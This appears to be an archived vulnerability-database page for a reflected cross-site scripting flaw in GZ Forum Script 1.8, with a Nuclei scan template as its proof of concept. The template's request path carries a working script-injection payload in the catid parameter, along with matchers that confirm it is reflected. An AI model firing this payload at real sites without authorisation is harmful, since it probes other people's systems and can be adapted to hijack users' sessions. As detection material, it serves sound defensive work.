---
title: 'gz-forum-script-xss: GZ Forum Script 1.8 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: GZ Forum Script
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/gz-forum-script-xss.yaml
biupoc_url: https://poc.biu.life/ti/LJirCfT8NnG1ejXLC5F2LXCTSrQ9OQDzb78IR3yKr0gglR0yN1rDAA3n_JEAuJkCvuejr6BwPgDVCyGzsXG-tkR4e8wVUBsKftjF8Q
references:
- https://www.exploit-db.com/exploits/51559
- https://cve.imfht.com/detail/CVE-2023-3554?lang=en
- https://vuldb.com/vuln/233348
- https://devhub.checkmarx.com/cve-details/cve-2023-3554/
- https://allsafe.az/webapps-gz-forum-script-1-8-stored-cross-site-scripting-xss/
---

# gz-forum-script-xss: GZ Forum Script 1.8 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LJirCfT8NnG1ejXLC5F2LXCTSrQ9OQDzb78IR3yKr0gglR0yN1rDAA3n_JEAuJkCvuejr6BwPgDVCyGzsXG-tkR4e8wVUBsKftjF8Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：GZ Forum Script
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cross-site scripting (XSS) is an attack in which an attacker injects malicious executable scripts into the code of a trusted application or website. Attackers often initiate an XSS attack by sending a malicious link to a user and enticing the user to click it.

## PoC

```yaml
id: gz-forum-script-xss

info:
  name: GZ Forum Script 1.8 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Cross-site scripting (XSS) is an attack in which an attacker injects malicious executable scripts into the code of a trusted application or website. Attackers often initiate an XSS attack by sending a malicious link to a user and enticing the user to click it.
  reference:
    - https://www.exploit-db.com/exploits/51559
    - https://gzscripts.com/gz-forum-script.html
  classification:
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
  tags: gzforum,xss,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/preview.php?controller=Load&action=index&catid=moztj%22%3E%3Cscript%3Ealert(document.domain)%3C%2fscript%3Ems3ea&down_up=a"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "><script>alert(document.domain)</script>") && contains(body, "New Topic")'
          - 'contains(content_type, "text/html")'
        condition: and
# digest: 4a0a00473045022100c0e62b0fb3b9e1e84b6df9d8e2c967669f2885fa8d7e5f307be99ceb12ccc7d6022066b2b02d1a530bea3c27b9d789d5a83cce26d05a9a8f8c2d59999d4e0cdc3fb7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gz-forum-script-xss-gz-forum-script-1-8-cross-site-scripting.yaml`](../../pocs/2025/2025_gz-forum-script-xss-gz-forum-script-1-8-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/gz-forum-script-xss.yaml
- https://www.exploit-db.com/exploits/51559
- https://cve.imfht.com/detail/CVE-2023-3554?lang=en
- https://vuldb.com/vuln/233348
- https://devhub.checkmarx.com/cve-details/cve-2023-3554/
- https://allsafe.az/webapps-gz-forum-script-1-8-stored-cross-site-scripting-xss/
